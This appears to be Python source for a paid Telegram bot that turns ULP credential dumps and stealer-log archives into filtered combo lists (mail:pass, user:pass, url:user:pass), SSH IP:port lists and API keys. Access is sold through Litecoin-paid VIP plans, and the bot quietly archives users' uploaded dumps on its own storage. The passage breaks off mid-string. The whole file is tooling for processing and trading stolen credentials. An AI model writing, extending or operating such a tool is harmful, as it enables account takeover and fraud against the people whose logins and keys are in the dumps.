"""
ULP → Combo Bot  —  Full Featured

Flow:
  .txt file / direct link  → ask keywords → extract → send
  archive (zip/rar/7z)     → password? → method (TXTs | Logs) → keywords → extract → send
  /batch url1 ; url2 ; ... → download each sequentially → domain menu per file

Commands:
  /start      — welcome
  /help       — instructions
  /batch      — process multiple links in sequence
  /combo_mode — toggle output format (combo-only vs full-line url:user:pass)
  /cancel     — abort current operation
"""

import asyncio
import contextlib
import io
import logging
import os
import re
import shutil
import tempfile
import time

from telegram import (
    InlineKeyboardButton, InlineKeyboardMarkup, Update,
)
from telegram.error import RetryAfter, BadRequest, TimedOut, NetworkError

async def _safe_answer(q, *args, **kwargs):
    """Answer callback; ignore expired/invalid query ids."""
    try:
        text = args[0] if args else kwargs.get("text")
        show_alert = kwargs.get("show_alert", False)
        url = kwargs.get("url")
        cache_time = kwargs.get("cache_time")
        bot = q.get_bot()
        await bot.answer_callback_query(
            callback_query_id=q.id,
            text=text,
            show_alert=show_alert,
            url=url,
            cache_time=cache_time,
        )
    except BadRequest as e:
        msg = str(e).lower()
        if "too old" in msg or "query id is invalid" in msg or "query is too old" in msg:
            return
        if "already answered" in msg:
            return
        raise
    except (TimedOut, NetworkError):
        return


from telegram.constants import ChatAction, ParseMode
from telegram.ext import (
    ApplicationBuilder, CallbackQueryHandler,
    CommandHandler, ContextTypes, MessageHandler, filters,
    PicklePersistence,
)

from combo    import (extract as combo_extract, extract_all as combo_extract_all,
                      extract_combos_formatted, extract_coupons,
                      extract_from_file as combo_extract_file,
                      extract_all_from_file as combo_extract_all_file, get_stats,
                      special_kind, extract_special,
                      extract_special_from_file)
import archiver
from archiver import extract as arc_extract, read_txt_lines, is_archive
import ulp_store
import ulp_hunt
from keys     import (is_admin, is_authorised, generate_keys, redeem_key,
                      stats as key_stats, access_status, grant_plan,
                      free_uses_left, try_consume_free_use,
                      get_order, open_orders, mark_order_paid, expire_order,
                      expire_stale_orders, grant_lifetime, revoke_access,
                      revenue_usd, ADMIN_IDS, FREE_DAILY_LIMIT,
                      ban_user, unban_user, is_banned, ban_info, banned_list,
                      set_locked, is_locked, all_user_ids, vip_users,
                      recent_orders)
import plans
import ltcpay
import smartdb
import sniper as sniper_mod
from emojis import e, esc

logger = logging.getLogger(__name__)
logging.basicConfig(format="%(asctime)s %(levelname)s — %(message)s",
                    level=logging.INFO)
# httpx logs full request URLs, which contain the bot token — keep it quiet.
logging.getLogger("httpx").setLevel(logging.WARNING)

MAX_TG_FILE    = 20 * 1024 * 1024       # 20 MB Telegram Bot-API limit
MAX_LINK_MB    = 500
MAX_FILE_BYTES = 200 * 1024 ** 3        # 200 GB hard cap per file
DISK_RESERVE   = 512 * 1024 * 1024     # keep 512 MB free at all times
PREVIEW_LINES  = 12
PROGRESS_UPDATE_INTERVAL = 1            # seconds between progress bar edits
DONE_BAR_PAUSE = 0.8                    # seconds the 100% bar stays visible before ✅ message


# ── States ────────────────────────────────────────────────────────────────────
class S:
    IDLE          = "IDLE"
    WAIT_PASS     = "WAIT_PASS"       # waiting for archive password text
    WAIT_KEYWORD  = "WAIT_KEYWORD"    # waiting for keyword(s) input
    BATCH         = "BATCH"           # /batch URL mode active
    COLLECT_FILES = "COLLECT_FILES"   # /batchfiles — collecting files before processing
    ADM_GIVE_ID   = "ADM_GIVE_ID"     # admin panel: waiting for target user id
    ADM_REVOKE_ID = "ADM_REVOKE_ID"   # admin panel: waiting for target user id
    ADM_BAN_ID    = "ADM_BAN_ID"       # admin panel: waiting for target user id
    ADM_UNBAN_ID  = "ADM_UNBAN_ID"     # admin panel: waiting for target user id
    ADM_BROADCAST = "ADM_BROADCAST"   # admin panel: waiting for broadcast text
    ADM_ADDR      = "ADM_ADDR"         # admin panel: waiting for new crypto address


# ── Design tokens: one visual language for every user-facing card ────────────
DIV = "━━━━━━━━━━━━━━━━━━━━"          # 20-cell divider


def card(icon: str, title: str, body: str) -> str:
    """Standard card: premium-emoji header, divider, body."""
    return f"{e(icon)} <b>{title}</b>\n{DIV}\n{body}"


# ── Keyboards ──────────────────────────────────────────────────────────────────

def _kb_password(batch_info: dict = None):
    rows = [[
        InlineKeyboardButton("🔓  No password",  callback_data="pass_none"),
        InlineKeyboardButton("🔐  Has password", callback_data="pass_yes"),
    ]]
    if batch_info:
        rows.append([InlineKeyboardButton(
            f"⏭  Skip · file {batch_info['current']}/{batch_info['total']}",
            callback_data="next_file",
        )])
    return InlineKeyboardMarkup(rows)


def _kb_domains(top_domains: list, batch_info: dict = None) -> InlineKeyboardMarkup:
    """Extract All | IP:Port + API keys | Sniper + Done (+ Next file)."""
    rows = [
        [InlineKeyboardButton("📥  Extract all combos", callback_data="extract_all")],
        [
            InlineKeyboardButton("🌐  IP:Port",  callback_data="extract_ip"),
            InlineKeyboardButton("🔑  API keys", callback_data="extract_api"),
        ],
        [
            InlineKeyboardButton("🎯  Smart Sniper", callback_data="snipe:menu"),
            InlineKeyboardButton("✅  Done",         callback_data="done"),
        ],
    ]
    if batch_info:
        rows.append([InlineKeyboardButton(
            f"➡️  Next file · {batch_info['current']}/{batch_info['total']}",
            callback_data="next_file",
        )])
    return InlineKeyboardMarkup(rows)


def _kb_combo_mode(current: str):
    def mark(key, label):
        return f"✅  {label}" if current == key else label
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(mark("combo", "🎯  Any login:pass"), callback_data="mode_combo")],
        [
            InlineKeyboardButton(mark("mail_pass", "📧  mail:pass"), callback_data="mode_mail_pass"),
            InlineKeyboardButton(mark("user_pass", "👤  user:pass"), callback_data="mode_user_pass"),
        ],
        [
            InlineKeyboardButton(mark("id_pass", "🆔  id:pass"), callback_data="mode_id_pass"),
            InlineKeyboardButton(mark("phone_pass", "📱  phone:pass"), callback_data="mode_phone_pass"),
        ],
        [
            InlineKeyboardButton(mark("full", "🔗  url:user:pass"), callback_data="mode_full"),
            InlineKeyboardButton(mark("all", "🗂  ALL formats"), callback_data="mode_all"),
        ],
    ])


_COMBO_MODE_DESC = {
    "combo":      ("Any login:pass", "every valid login:password pair"),
    "mail_pass":  ("mail:pass",      "email logins only"),
    "user_pass":  ("user:pass",      "username logins only (no @)"),
    "id_pass":    ("id:pass",        "numeric IDs only"),
    "phone_pass": ("phone:pass",     "phone-number logins only"),
    "full":       ("url:user:pass",  "full ULP lines, with the site URL"),
    "all":        ("ALL formats",    "mail + user + phone + id, without the URL"),
}


def _combo_mode_text(current: str) -> str:
    name, desc = _COMBO_MODE_DESC.get(current, _COMBO_MODE_DESC["combo"])
    return card("settings", "OUTPUT FORMAT", (
        f"<b>Current</b>  ·  <b>{name}</b>\n"
        f"<i>{desc}</i>\n"
        f"{DIV}\n"
        f"{e('idea')} <i>Pick a format below — it applies to every extraction.</i>"
    ))



# ── Helpers ───────────────────────────────────────────────────────────────────

def _bar(pct: int, width: int = 12) -> str:
    """Return a Unicode block progress bar, e.g. ████████░░░░ 67%"""
    filled = round(width * pct / 100)
    return "█" * filled + "░" * (width - filled) + f" {pct}%"


def _sys_stats() -> str:
    """Return one-line system stats: CPU │ RAM │ Free disk."""
    try:
        import psutil, shutil
        cpu  = psutil.cpu_percent(interval=0.1)
        ram  = psutil.virtual_memory().percent
        free = shutil.disk_usage("/tmp").free / (1024 ** 3)
        return f"CPU: {cpu:.1f}% │ RAM: {ram:.1f}% │ Free: {free:.2f} GiB"
    except Exception:
        return ""


def _disk_free() -> str:
    """Return free disk space on /tmp as a human-readable string."""
    try:
        free = shutil.disk_usage("/tmp").free
        gb = free / (1024 ** 3)
        if gb >= 1:
            return f"{gb:.1f} GB"
        return f"{free / (1024**2):.0f} MB"
    except Exception:
        return "?"


def _check_disk_space(needed_bytes: int) -> str | None:
    """
    Return an error message string if there is not enough disk space,
    or None if the download is safe to proceed.

    Rules:
      • File must not exceed MAX_FILE_BYTES (200 GB hard cap).
      • After download, at least DISK_RESERVE (512 MB) must remain free.
    """
    if needed_bytes > MAX_FILE_BYTES:
        gb = needed_bytes / 1024 ** 3
        return (
            f"❌ File too large: `{gb:.1f} GB`\n"
            f"Maximum supported file size is `{MAX_FILE_BYTES // 1024**3} GB`."
        )
    try:
        free = shutil.disk_usage("/tmp").free
        required = needed_bytes + DISK_RESERVE
        if free < required:
            free_gb  = free / 1024 ** 3
            need_gb  = required / 1024 ** 3
            return (
                f"❌ Not enough disk space.\n"
                f"💾 Free: `{free_gb:.1f} GB`  —  Need: `{need_gb:.1f} GB`\n"
                "Free up space or try a smaller file."
            )
    except Exception:
        pass   # can't stat → allow and let the download fail naturally
    return None


def _eta_str(seconds: float) -> str:
    """Format seconds into a compact human-readable ETA (45s, 3m 12s, 2h 05m, 3d 04h)."""
    try:
        seconds = float(seconds)
    except (TypeError, ValueError):
        return "—"
    if not (seconds > 0) or seconds == float("inf"):
        return "—"
    secs = int(seconds)
    if secs < 60:
        return f"{secs}s"
    if secs < 3600:
        return f"{secs // 60}m {secs % 60:02d}s"
    if secs < 86400:
        return f"{secs // 3600}h {(secs % 3600) // 60:02d}m"
    return f"{secs // 86400}d {(secs % 86400) // 3600:02d}h"


def _fmt_size(b: int) -> str:
    """Format byte count as human-readable size (auto GB/MB/KB)."""
    if b >= 1_073_741_824:
        return f"{b / 1_073_741_824:.2f} GB"
    if b >= 1_048_576:
        return f"{b / 1_048_576:.1f} MB"
    return f"{b / 1024:.0f} KB"


def _fmt_speed(bps: float) -> str:
    """Format bytes/s as human-readable speed."""
    if bps >= 1_073_741_824:
        return f"{bps / 1_073_741_824:.2f} GB/s"
    if bps >= 1_048_576:
        return f"{bps / 1_048_576:.1f} MB/s"
    if bps >= 1024:
        return f"{bps / 1024:.0f} KB/s"
    return "…"


def _progress_text(
    done: int,
    total: int,
    start_t: float,
    prev: list,
    worker_speeds: list = None,
    worker_statuses: list = None,
    mode_label: str = "",
    chunk_speed: float = None,
) -> str:
    """
    Build a progress bar line with speed, ETA, and (when parallel) per-worker info.
    prev = [prev_done, prev_time]  (mutated in place)
    Speed shown as average since download start (stable, no early-jitter).
    worker_speeds / worker_statuses are supplied by the parallel downloader only.
    mode_label, when set, is appended as e.g. [4 workers] at the end of the bar line.
    chunk_speed, when provided, overrides the global-average speed with the most recent
    inter-chunk rate (bytes downloaded since the last progress callback / elapsed time).
    """
    import time
    now     = time.monotonic()
    prev[0] = done
    prev[1] = now

    elapsed = max(now - start_t, 0.5)   # time since download began
    avg_speed = done / elapsed          # average bytes/s — stable from the first chunk

    # Use the per-chunk rate when available (MTProto path); fall back to global average.
    speed   = chunk_speed if (chunk_speed is not None and chunk_speed >= 512) else avg_speed

    spd_str = _fmt_speed(speed) if speed >= 512 else "…"

    if total and speed > 0:
        pct  = done * 100 // total
        eta_str = _eta_str((total - done) / speed)
        base = (f"{_bar(pct)}  ·  {_fmt_size(done)} / {_fmt_size(total)}\n"
                f"⚡ {spd_str}  ·  ETA {eta_str}")
    elif total:
        pct  = done * 100 // total
        base = f"{_bar(pct)}  ·  {_fmt_size(done)} / {_fmt_size(total)}"
    else:
        SNAKE = 4
        W     = 14
        pos   = int(done / (50 * 1_048_576)) % (W + SNAKE)
        bar   = "".join("█" if pos <= i < pos + SNAKE else "░" for i in range(W))
        base  = f"{bar}  ·  ⚡ {spd_str}  ·  {_fmt_size(done)}"

    if mode_label:
        base += f"  ·  {mode_label}"

    # ── Per-worker line (parallel downloads only) ──────────────────────────
    if worker_statuses:
        n_slow     = sum(1 for s in worker_statuses if s == "slow")
        n_active   = sum(1 for s in worker_statuses if s in ("active", "slow"))
        n_retrying = sum(1 for s in worker_statuses if s == "retrying")
        n_done     = sum(1 for s in worker_statuses if s == "done")
        n_total    = len(worker_statuses)

        parts = []
        if n_active or n_done < n_total:
            parts.append(f"⚡ {n_active}/{n_total} workers")
        if n_done:
            parts.append(f"✓ {n_done} done")
        if n_retrying:
            parts.append(f"⚠️ {n_retrying} retrying…")
        if n_slow:
            label = "chunk" if n_slow == 1 else "chunks"
            parts.append(f"⚠️ {n_slow} slow {label}")

        if worker_speeds and n_active > 0:
            active_speeds = [
                worker_speeds[i]
                for i, s in enumerate(worker_statuses)
                if s in ("active", "slow") and i < len(worker_speeds)
            ]
            if active_speeds:
                fastest = max(active_speeds)
                slowest = min(active_speeds)
                if fastest > 512:
                    if fastest - slowest > 512 * 1024:
                        parts.append(
                            f"{_fmt_speed(slowest)}–{_fmt_speed(fastest)}/worker"
                        )
                    else:
                        parts.append(f"~{_fmt_speed(fastest)}/worker")

        if parts:
            base += "\n" + "  ·  ".join(parts)

    return base


def _mode(ctx: ContextTypes.DEFAULT_TYPE) -> str:
    return ctx.user_data.get("combo_mode", "combo")


_KEYWORD_SPLIT_RE = re.compile(r"[,;|\n\r\t]+|،|؛")


def parse_keywords(text: str) -> list[str]:
    """Split user input into keywords: comma / semicolon / pipe / newline.
    Supports Arabic comma ، and semicolon ؛. Dedupe case-insensitively."""
    out, seen = [], set()
    for part in _KEYWORD_SPLIT_RE.split(text or ""):
        kw = part.strip()
        if not kw:
            continue
        low = kw.lower()
        if low in seen:
            continue
        seen.add(low)
        out.append(kw)
    return out


def _safe_label_name(label: str) -> str:
    """Turn a result label (e.g. '@gmail.com' or 'IP:PORT') into a safe filename stem."""
    stem = re.sub(r"[^A-Za-z0-9._-]+", "_", (label or "").strip('"@'))
    return stem.strip("_.")[:40] or "results"


def _filter_mode_results(results: list, mode: str) -> list:
    """Post-filter by combo mode using extract_combos_formatted rules."""
    mode = (mode or "combo").lower()
    if mode in ("full", "ulp"):
        return results
    # Re-filter via helper on synthetic lines
    try:
        return extract_combos_formatted(results, "", mode)
    except Exception:
        return results


def _state(ctx: ContextTypes.DEFAULT_TYPE) -> str:
    return ctx.user_data.get("state", S.IDLE)

def _in_batch(ctx: ContextTypes.DEFAULT_TYPE) -> bool:
    """True whenever batch metadata is present — includes keyword-wait phase."""
    return (ctx.user_data.get("batch_total") is not None
            or bool(ctx.user_data.get("batch_urls_pending"))
            or bool(ctx.user_data.get("_active_task") and not ctx.user_data.get("_active_task").done()
                    if ctx.user_data.get("_active_task") else False))

def _set_state(ctx: ContextTypes.DEFAULT_TYPE, state: str):
    ctx.user_data["state"] = state

def _reset(ctx: ContextTypes.DEFAULT_TYPE):
    # Cancel any in-flight download task first
    task: asyncio.Task | None = ctx.user_data.get("_active_task")
    if task and not task.done():
        task.cancel()
    tmp = ctx.user_data.pop("tmp_dir", None)
    if tmp and os.path.isdir(tmp):
        shutil.rmtree(tmp, ignore_errors=True)
    keep = {"combo_mode": ctx.user_data.get("combo_mode", "combo")}
    ctx.user_data.clear()
    ctx.user_data.update(keep)
    _set_state(ctx, S.IDLE)

def _make_tmp(ctx: ContextTypes.DEFAULT_TYPE) -> str:
    tmp = ctx.user_data.get("tmp_dir")
    if not tmp or not os.path.isdir(tmp):
        tmp = tempfile.mkdtemp(prefix="combo_")
        ctx.user_data["tmp_dir"] = tmp
    return tmp


async def _persist_one_file(ctx: ContextTypes.DEFAULT_TYPE, uid: int,
                            path: str, name: str) -> int:
    """Copy one fully-downloaded source ULP into durable storage (threaded,
    best-effort). Idempotent per path within the session."""
    seen: set = set(ctx.user_data.get("_ulp_persisted") or ())
    if path in seen or not os.path.isfile(path):
        return 0
    rec = await asyncio.to_thread(ulp_store.store_ulp, uid, path, name)
    if rec.get("stored"):
        seen.add(path)
        ctx.user_data["_ulp_persisted"] = list(seen)
        logger.info("ULP archived → %s (%s, %d bytes)", rec["path"], name, rec["size"])
        return 1
    logger.info("ULP archive skipped (%s): %s", name, rec.get("reason"))
    return 0


async def _persist_session_ulps(ctx: ContextTypes.DEFAULT_TYPE, uid: int) -> int:
    """Archive this session's source ULP files at session finish.
    Covers: single-file / archive / large-TG flows (file_path) and
    /batchfiles queue (tmp_dir/{idx}_{name}). Returns files archived."""
    n = 0
    fp = ctx.user_data.get("file_path")
    if fp:
        n += await _persist_one_file(ctx, uid, fp,
                                     ctx.user_data.get("file_name") or os.path.basename(fp))
    tmp = ctx.user_data.get("tmp_dir")
    if tmp:
        for i, q in enumerate(ctx.user_data.get("batchfiles_queue") or [], 1):
            n += await _persist_one_file(ctx, uid,
                                         os.path.join(tmp, f"{i}_{q.get('name', 'file')}"),
                                         q.get("name", "file"))
    return n


def _extract_board(pct: int, done: int, tot: int, hits: int,
                   speed: float, eta_s: float, keyword: str, mode: str) -> str:
    """Live extraction board — same visual language as every other card."""
    bar_n = min(20, max(0, int(20 * pct / 100)))
    bar   = "█" * bar_n + "░" * (20 - bar_n)
    spd   = f"{speed:,.0f} lines/s" if speed and speed > 0 else "…"
    eta   = _eta_str(eta_s) if (speed and speed > 0 and eta_s and eta_s > 0) else "—"
    return (
        f"{e('search')} <b>EXTRACTING</b>\n"
        f"{DIV}\n"
        f"<code>[{bar}] {pct:>3}%</code>\n"
        f"{e('chart')} <b>Lines</b>  {done:,} / {tot:,}\n"
        f"{e('check')} <b>Hits</b>  {hits:,}\n"
        f"{e('bolt')} <b>Speed</b>  {spd}\n"
        f"{e('timer')} <b>ETA</b>  {eta}\n"
        f"{e('key')} <b>Key</b>  <code>{esc(keyword or 'ALL')}</code>\n"
        f"{e('settings')} <b>Mode</b>  <code>{esc(mode)}</code>\n"
        f"{DIV}"
    )


async def _extract_with_progress(msg, ctx, lines, keyword, full_ln: bool, source_name: str):
    """Run combo extract with live progress board (lines / hits / ETA / keyword)."""
    import time as _time
    total = len(lines) if lines else 0
    kind = special_kind(keyword)
    status = await reply_html(
        msg,
        _extract_board(0, 0, total, 0, 0.0, 0, keyword, _mode(ctx)),
    )
    state = {"done": 0, "tot": total, "hits": 0, "last": 0.0}

    def progress(done, tot, hits):
        state["done"] = done
        state["tot"] = tot
        state["hits"] = hits

    # run in thread; poll state and edit message
    loop = asyncio.get_event_loop()
    t0 = _time.time()
    if kind:
        # Built-in special extractor: ip / ssh / api (already formatted)
        fut = loop.run_in_executor(
            None, lambda: extract_special(lines, kind, progress))
    else:
        fut = loop.run_in_executor(
            None,
            lambda: (
                combo_extract_all(lines, full_ln, progress)
                if not keyword or keyword.lower() in ("all", "*")
                else combo_extract(lines, keyword, full_ln, progress)
            ),
        )
    while not fut.done():
        await asyncio.sleep(0.6)
        now = _time.time()
        if now - state["last"] < 0.6:
            continue
        state["last"] = now
        done = state.get("done", 0)
        tot = state.get("tot", total) or total or 1
        hits = state.get("hits", 0)
        elapsed = now - t0
        # Only show speed/ETA once a real sample exists — a handful of lines
        # in the first fraction of a second would otherwise produce an absurd
        # multi-year ETA (e.g. "1223861m 53s").
        if done >= min(1000, tot) and elapsed >= 0.3:
            speed = done / elapsed
            eta = max(0.0, (tot - done) / speed) if speed > 0 else 0.0
        else:
            speed, eta = 0.0, 0.0
        pct = max(0, min(100, int(100 * done / tot))) if tot else 0
        text = _extract_board(pct, done, tot, hits, speed, eta,
                              keyword, _mode(ctx))
        try:
            await edit_html(status, text)
        except Exception:
            pass
    results, label = await fut
    if not kind:
        results = _filter_mode_results(results, _mode(ctx))
    elapsed = _time.time() - t0
    hits = len(results)
    try:
        await edit_html(
            status,
            f"{e('ok')} <b>EXTRACTION COMPLETE</b>  ·  <i>{elapsed:.1f}s</i>\n"
            f"{DIV}\n"
            f"{e('chart')} <b>Lines</b>  {total:,}\n"
            f"{e('check')} <b>Hits</b>  {hits:,}\n"
            f"{e('key')} <b>Key</b>  <code>{esc(keyword or 'ALL')}</code>\n"
            f"{e('settings')} <b>Mode</b>  <code>{esc(_mode(ctx))}</code>\n"
            f"{DIV}"
        )
    except Exception:
        pass
    await _send_results(msg, ctx, results, label if keyword else (label or "ULP"), source_name)
    return results, label


async def _send_results(
    msg,                           # telegram.Message (works from both handlers & callbacks)
    ctx: ContextTypes.DEFAULT_TYPE,
    results: list,
    label: str,
    source_name: str,
):
    """Send preview + file for one keyword result set."""
    count = len(results)
    if not results:
        await reply_html(msg,
            f"{e('no')} <b>No matches</b>\n"
            f"{DIV}\n"
            f"<b>{esc(label)}</b> wasn't found in <code>{esc(source_name)}</code>.\n"
            f"{e('idea')} <i>Try another keyword, or pick a format in /combo_mode.</i>")
        return

    unit = "results" if label in ("IP:PORT", "IP:22", "API Keys") else "combos"
    await reply_html(msg,
        f"{e('ok')} <b>RESULTS READY</b>\n"
        f"{DIV}\n"
        f"🔑 <b>Keyword</b>  <code>{esc(label)}</code>\n"
        f"{e('box')} <b>{'Results' if unit == 'results' else 'Combos'}</b>  <b>{count:,}</b>\n"
        f"{e('note')} <b>Source</b>  <code>{esc(source_name)}</code>")

    safe    = _safe_label_name(label)
    outname = f"{_safe_label_name(source_name.rsplit('.', 1)[0])}_{safe}.txt"
    await ctx.bot.send_document(
        chat_id  = msg.chat.id,
        document = io.BytesIO("\n".join(results).encode()),
        filename = outname,
        caption  = f"🗂 {label} • {count:,} {unit}",
    )


# ── Commands ──────────────────────────────────────────────────────────────────

# ── Premium-emoji HTML messaging ────────────────────────────────────────────
import re as _re
_TG_EMOJI = _re.compile(r"<tg-emoji emoji-id=\"\d+\">(.*?)</tg-emoji>")

async def _send(coro_fn, text, **kw):
    """Send HTML (with premium emoji). On BadRequest, retry once with the
    custom-emoji tags stripped so messaging never breaks."""
    kw.setdefault("parse_mode", ParseMode.HTML)
    kw.setdefault("disable_web_page_preview", True)
    try:
        return await coro_fn(text, **kw)
    except BadRequest:
        return await coro_fn(_TG_EMOJI.sub(r"\1", text), **kw)


async def reply_html(message, text, **kw):
    return await _send(message.reply_text, text, **kw)


async def send_html(bot, chat_id, text, **kw):
    return await _send(lambda t, **k: bot.send_message(chat_id, t, **k), text, **kw)


async def edit_html(message, text, **kw):
    """Edit a message to HTML (premium emoji), stripping tags if Telegram rejects."""
    kw.setdefault("parse_mode", ParseMode.HTML)
    kw.setdefault("disable_web_page_preview", True)
    try:
        return await message.edit_text(text, **kw)
    except BadRequest:
        return await message.edit_text(_TG_EMOJI.sub(r"\1", text), **kw)


# ── VIP priority: paid users never queue behind free users ───────────────────
_FREE_SEM = asyncio.Semaphore(int(os.environ.get("FREE_CONCURRENCY", "2")))

@contextlib.asynccontextmanager
async def vip_gate(uid: int):
    """Paid/lifetime/admin users run immediately; free users share a small
    pool so heavy free jobs can never make a paying customer wait."""
    if is_authorised(uid):
        yield
    else:
        async with _FREE_SEM:
            yield


def _access_gate(uid: int) -> str | None:
    """Return a block message if this user may not use the bot right now,
    otherwise None. Admins always pass."""
    if is_admin(uid):
        return None
    if is_banned(uid):
        info = ban_info(uid)
        reason = f"\n{e('doc')} Reason: {esc(info['reason'])}" if info and info.get("reason") else ""
        return (f"{e('ban')} <b>You are banned from this bot.</b>{reason}\n"
                f"Contact the admin if you think this is a mistake.")
    locked, msg = is_locked()
    if locked:
        return (f"{e('lock')} <b>Bot is under maintenance.</b>\n"
                f"{esc(msg) if msg else 'Please try again later.'}")
    return None


# ── Plans / payments helpers ────────────────────────────────────────────────

_PLAN_EMOJI = {"3d": "⚡", "7d": "🔥", "14d": "👑"}

_PLAN_FEATURES = {
    "3d":  "3 days of full access",
    "7d":  "1 week of full access",
    "14d": "2 weeks of full access · best value",
}

_VIP_PERKS = (
    "  ♾️  Unlimited extractions & downloads\n"
    "  ⚡  Priority processing — no queue\n"
    "  📦  Batch links & batch files\n"
    "  🗜️  Archives — .zip · .rar · .7z\n"
    "  🤖  VIP activates automatically")


def _plans_keyboard() -> InlineKeyboardMarkup:
    rows = []
    for code, pl in plans.PLANS.items():
        em = _PLAN_EMOJI.get(code, "💎")
        rows.append([InlineKeyboardButton(
            f"{em}  {pl['label']} — ${pl['price']}", callback_data=f"buy:{code}")])
    rows.append([
        InlineKeyboardButton("📊  My status", callback_data="status"),
        InlineKeyboardButton("🎁  Redeem key", callback_data="havekey"),
    ])
    return InlineKeyboardMarkup(rows)


async def send_plans(message, note: str = ""):
    note = (esc(note.replace("`", "").replace("*", "")) + "\n\n") if note else ""
    lines = [
        f"{note}"
        f"{e('diamond')} <b>ULP PREMIUM</b>",
        "<i>Instant VIP · pay with Litecoin · activates automatically</i>",
        DIV,
    ]
    for code, pl in plans.PLANS.items():
        em = _PLAN_EMOJI.get(code, "💎")
        lines.append(
            f"{em}  <b>{esc(pl['label'])}</b> — <b>${pl['price']}</b>"
            f"  <i>· {esc(_PLAN_FEATURES.get(code, ''))}</i>"
        )
    lines += [
        DIV,
        f"{e('spark')} <b>Every plan includes</b>",
        _VIP_PERKS,
        "",
        f"{e('free')} <b>Free tier</b>  ·  {FREE_DAILY_LIMIT} uses per day",
        f"{e('key')} <b>Have a key?</b>  Tap <b>🎁 Redeem key</b> or /redeem KEY",
        DIV,
        f"{e('cart')} <b>Pick a plan to pay 👇</b>",
    ]
    await reply_html(message, "\n".join(lines), reply_markup=_plans_keyboard())


def _owner_ids() -> list[int]:
    ids = set(ADMIN_IDS)
    try:
        oid = int(os.environ.get("OWNER_ID", "0"))
        if oid:
            ids.add(oid)
    except ValueError:
        pass
    return list(ids)


async def _notify_admins(bot, text: str):
    for aid in _owner_ids():
        try:
            await send_html(bot, aid, text)
        except Exception:
            pass


async def _activate_order(bot, order_id: str) -> bool:
    """Grant VIP for a confirmed order exactly once (idempotent) + notify."""
    o = get_order(order_id)
    if not o or o["status"] != "paid":
        return False
    expiry = grant_plan(o["user_id"], o["plan"], o["days"])
    pl = plans.plan(o["plan"]); label = pl["label"] if pl else o["plan"]
    exp = "lifetime" if expiry == "lifetime" else expiry[:10]
    try:
        await send_html(bot, o["user_id"],
            f"{e('party')} <b>PAYMENT CONFIRMED — YOU ARE NOW VIP!</b> {e('crown')}\n\n"
            f"{e('diamond')} Plan: <b>{esc(label)}</b>\n"
            f"{e('alarm')} Active until <code>{exp}</code> (UTC)\n\n"
            f"{e('spark')} <b>Your VIP perks:</b>\n"
            f"{_VIP_PERKS}\n"
            f"{e('rocket')} Send a <code>.txt</code>, archive, or link to start!")
    except Exception:
        pass
    await _notify_admins(bot,
        f"{e('money')} <b>SALE</b> {e('fire')}\n"
        f"User <code>{o['user_id']}</code> bought <b>{esc(label)}</b> "
        f"(${o['usd']}) — order <code>#{order_id}</code>.\n"
        f"{e('up')} Total revenue: <b>${revenue_usd():.2f}</b>")
    return True


async def _order_detected(bot, o: dict, txid: str):
    try:
        await send_html(bot, o["user_id"],
            f"{e('eyes')} <b>Your payment was detected!</b> {e('party')}\n\n"
            f"{e('timer')} Waiting for <b>{plans.LTC_CONFIRMATIONS}</b> confirmation(s) "
            f"on the Litecoin network — usually ~2–3 minutes.\n"
            f"{e('bolt')} Your VIP will unlock <b>automatically</b>, nothing to do.\n\n"
            f"{e('link')} TX: <code>{esc(txid)}</code>")
    except Exception:
        pass


async def _order_late(bot, o: dict, txid: str):
    try:
        await send_html(bot, o["user_id"],
            f"{e('no')} An LTC payment for order <code>#{o['order_id']}</code> "
            f"couldn't be auto-settled (wrong amount or sent after expiry).\n"
            f"Contact the admin with tx <code>{esc(txid)}</code> for manual review.")
    except Exception:
        pass
    await _notify_admins(bot,
        f"{e('shield')} Manual review: order <code>#{o['order_id']}</code> "
        f"user <code>{o['user_id']}</code> tx <code>{esc(txid)}</code>.")


async def payment_poller(application):
    """Auto-settle LTC orders from on-chain data; survives restarts because
    open orders live in SQLite. Also expires stale quotes."""
    bot = application.bot
    while True:
        try:
            expire_stale_orders()
            await ltcpay.check_orders(
                on_detected=lambda o, t: _order_detected(bot, o, t),
                on_paid=lambda o, t: _activate_order(bot, o["order_id"]),
                on_late=lambda o, t: _order_late(bot, o, t),
            )
        except Exception as exc:
            logger.warning("LTC watcher error: %s", exc)
        await asyncio.sleep(25)


async def cmd_buy(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    await send_plans(update.effective_message)


async def cmd_plan(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    st = access_status(uid)
    if st["admin"]:
        await reply_html(update.effective_message,
            card("shield", "STATUS", (
                f"{e('crown')} <b>Administrator</b>\n"
                f"{e('bolt')} Unlimited access · no limits")))
        return
    if st["authorised"] and not st["expires_at"]:
        await reply_html(update.effective_message,
            card("diamond", "VIP · LIFETIME", (
                f"{e('crown')} <b>LIFETIME VIP</b>\n"
                f"{e('bolt')} Unlimited · no queue · priority processing")))
        return
    if st["authorised"] and st["expires_at"]:
        await reply_html(update.effective_message,
            card("ok", "VIP ACTIVE", (
                f"📌 <b>Plan</b>  ·  <b>{esc(st['plan'])}</b>\n"
                f"{e('alarm')} <b>Until</b>  ·  <code>{esc(st['expires_at'][:10])}</code> UTC\n"
                f"{e('bolt')} <i>Unlimited · no queue — extend any time with /buy</i>")))
        return
    left = free_uses_left(uid)
    await send_plans(update.effective_message,
                     note=f"🆓 Free tier — {left}/{FREE_DAILY_LIMIT} uses left today.")


def _start_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("💎  Plans & pricing", callback_data="goto_plans")],
        [
            InlineKeyboardButton("📊  My status", callback_data="status"),
            InlineKeyboardButton("📖  Help", callback_data="goto_help"),
        ],
        [
            InlineKeyboardButton("🔐  Login", callback_data="login_start"),
            InlineKeyboardButton("🔗  Connect", callback_data="connect_start"),
        ],
    ])


async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    _reset(ctx)
    uid = update.effective_user.id
    gate = _access_gate(uid)
    if gate:
        await reply_html(update.message, gate)
        return
    kb = _start_keyboard()
    name = esc((getattr(update.effective_user, "first_name", "") or "").strip() or "there")
    if not is_authorised(uid):
        left = free_uses_left(uid)
        await reply_html(update.message,
            f"{e('bolt')} <b>ULP → COMBO</b>\n"
            f"{DIV}\n"
            f"{e('wave')} <b>Hey {name}</b> — send a file and I'll do the rest.\n\n"
            f"{e('box')} <b>SEND</b>\n"
            f"  <code>.txt</code> dumps\n"
